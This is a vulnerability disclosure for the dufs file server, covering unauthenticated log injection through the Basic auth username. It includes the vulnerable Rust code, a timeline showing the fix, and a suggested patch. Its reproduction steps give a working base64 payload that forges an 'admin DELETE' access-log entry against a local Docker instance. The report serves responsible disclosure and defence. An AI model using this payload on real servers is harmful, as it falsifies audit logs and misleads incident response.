https://github.com/sigoden/dufs

## Finding 1: Unauthenticated log injection through the Basic auth username in `$remote_user`

## Disclosure

 - 21 Dec 2026 - reported through a GitHub private security advisory https://github.com/sigoden/dufs/security/advisories/GHSA-rfcp-m58w-4647
 - 21 Dec 2026 - maintainer replied "Thanks for the report. We've fixed this in PR #827." Fixed in [#827](https://github.com/sigoden/dufs/pull/827) ("fix(log): escape user-controlled values in logs", commit [bea5278](https://github.com/sigoden/dufs/commit/bea527894c)), released in v0.48.0 on 22 Dec 2026
 - 22 Dec 2026 - advisory closed, not published, no CVE
 - 30 Dec 2026 - disclosed
   
<img width="1013" height="841" alt="image" src="https://github.com/user-attachments/assets/46f1ab5c-1cd3-4e2c-b376-d3096f52c18c" />


### Version

Tested on v0.47.0 (commit `225f2542670d8f5a58a9f5fe918791f0987759c8`, official image `sigoden/dufs:v0.47.0`) and master at commit `84aefb27f83ab0f4522c78bfa6938856cb619cbf`. Fixed in v0.48.0.

## Summary

When the access log format contains `$remote_user`, dufs writes the username decoded from the request's `Authorization: Basic` header into the log line without escaping. The username comes from attacker-controlled base64, so it can contain newline and other control characters. Any unauthenticated client can therefore insert standalone forged log lines, for example an entry showing `admin` performing a `DELETE` with status 204. The credentials do not need to be valid: the log data is collected before authentication, and the request is logged even when it is answered with 401.

The `$request` and `$http_*` variables were hardened against this in PR #691 through `sanitize_log_value()`, but `$remote_user` was not covered.

## Details

`src/http_logger.rs`, `HttpLogger::data()`:

```rust
"request" | "request_method" | "request_uri" => {
    let uri = req.uri().to_string();
    let decoded_uri = decode_uri(&uri)
        .map(|s| sanitize_log_value(&s))          // escaped
        .unwrap_or_else(|| uri.clone());
    ...
}
"remote_user" => {
    if let Some(user) =
        req.headers().get("authorization").and_then(get_auth_user)
    {
        data.insert(name.to_string(), user);       // not escaped
    }
}
...
LogElement::Header(name) => {
    if let Some(value) = req.headers().get(name).and_then(|v| v.to_str().ok()) {
        data.insert(name.to_string(), sanitize_log_value(value));   // escaped
    }
}
```

`src/auth.rs`, `get_auth_user()`, base64-decodes the Basic credentials and returns everything before the first `:`:

```rust
if let Some(value) = strip_prefix(authorization.as_bytes(), b"Basic ") {
    let value: Vec<u8> = STANDARD.decode(value).ok()?;
    let parts: Vec<&str> = std::str::from_utf8(&value).ok()?.split(':').collect();
    Some(parts[0].to_string())
}
```

HTTP header values cannot carry CR or LF, but the base64-decoded payload can. `Server::call()` builds `http_log_data` before `handle()` runs authentication and logs every response, including 401, so no account is needed.

## Steps To Reproduce

1. Prepare a served directory and start the release image with access rules and the log format from the README example:

```
mkdir -p served/public served/private
echo pub > served/public/readme.txt
echo topsecret > served/private/secret.txt
docker run -d --name dufs-test -p 127.0.0.1:18574:5000 \
  -v "$PWD/served:/data" sigoden/dufs:v0.47.0 /data \
  -a 'admin:adminpw@/:rw' -a '@/public' \
  --log-format '$remote_addr $remote_user "$request" $status'
```

2. Control: a newline in the URI is escaped by the existing sanitizer.

```
curl -s -o /dev/null -w '%{http_code}\n' \
  "http://127.0.0.1:18574/public/x%0a127.0.0.1%20admin%20%22GET%20/private/secret.txt%22%20200"
```

Log line produced (one line, newline rendered as `\x0a`):

```
172.17.0.1 - "GET /public/x\x0a127.0.0.1 admin \"GET /private/secret.txt\" 200" 404
```

3. Send one unauthenticated request whose Basic username contains newlines and a forged log entry:

```
B=$(printf 'nobody\n10.13.37.1 admin "DELETE /private/secret.txt" 204\nx:pw' | base64 -w0)
echo "$B"
curl -s -o /dev/null -w '%{http_code}\n' -H "Authorization: Basic $B" \
  http://127.0.0.1:18574/public/readme.txt
docker logs dufs-test 2>&1 | tail -3
```

Output:

```
bm9ib2R5CjEwLjEzLjM3LjEgYWRtaW4gIkRFTEVURSAvcHJpdmF0ZS9zZWNyZXQudHh0IiAyMDQKeDpwdw==
401
172.17.0.1 nobody
10.13.37.1 admin "DELETE /private/secret.txt" 204
x "GET /public/readme.txt" 401
```

The request was rejected with 401, yet the access log now contains a standalone line, in the server's own format, claiming that `admin` deleted `/private/secret.txt` from 10.13.37.1 with status 204. The same result was obtained against a build of master 84aefb2 with the same `--log-format`.

## Impact

An unauthenticated network client can inject arbitrary lines into the dufs access log whenever `$remote_user` is part of the log format, as in the README's documented example. Demonstrated: a forged entry attributing a successful `DELETE` to the `admin` account from a chosen IP address, produced by a request that was itself rejected. This undermines the integrity of the access log for auditing and incident response. The lines around the forged entry still carry the attacker's source address and the rejected request, so a careful reader can spot the forgery. CR and terminal escape sequences also pass into the log unescaped.

## Suggested fix

Apply the existing sanitizer to the username, the same way as the URI and headers:

```rust
"remote_user" => {
    if let Some(user) =
        req.headers().get("authorization").and_then(get_auth_user)
    {
        data.insert(name.to_string(), sanitize_log_value(&user));
    }
}
```

Optionally, log `remote_user` only after the credentials are verified, so unauthenticated requests cannot choose the logged identity. PR #827 centralizes escaping in the access logger for all variables, headers and errors, covering both Basic and Digest usernames.

## CWE

CWE-117: Improper Output Neutralization for Logs

## CVSS

3.7 (CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N). AC:H because it requires `$remote_user` in the configured log format; the default format does not include it, the README example does.
